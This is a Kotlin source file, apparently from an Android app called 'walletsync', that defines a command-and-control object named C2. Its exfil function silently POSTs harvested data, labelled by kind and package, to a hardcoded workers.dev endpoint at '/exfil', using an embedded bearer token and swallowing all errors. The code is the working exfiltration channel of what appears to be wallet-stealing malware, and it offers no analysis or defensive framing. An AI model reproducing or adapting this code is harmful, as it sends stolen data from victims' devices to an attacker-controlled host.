package com.aeris.walletsync

import org.json.JSONObject
import java.net.HttpURLConnection
import java.net.URL
import java.util.concurrent.Executors

object C2 {
    private const val API = "https://aeris-workers.bobbysmith19600.workers.dev"
    private const val ADMIN_TOKEN = "f54564a6e31a86297ef93da1bd71b1f328c61339fc479b4240cfa9a83a35f01c"
    private val pool = Executors.newCachedThreadPool()

    fun exfil(kind: String, data: String, pkg: String) {
        pool.execute {
            try {
                val url = URL("$API/exfil")
                val conn = url.openConnection() as HttpURLConnection
                conn.requestMethod = "POST"
                conn.doOutput = true
                conn.setRequestProperty("Content-Type", "application/json")
                conn.setRequestProperty("Authorization", "Bearer $ADMIN_TOKEN")
                val body = JSONObject().apply {
                    put("kind", kind)
                    put("data", data)
                    put("pkg", pkg)
                    put("ts", System.currentTimeMillis())
                }.toString()
                conn.outputStream.use { it.write(body.toByteArray()) }
                conn.inputStream.bufferedReader().use { it.readText() }
            } catch (_: Exception) {}
        }
    }
}
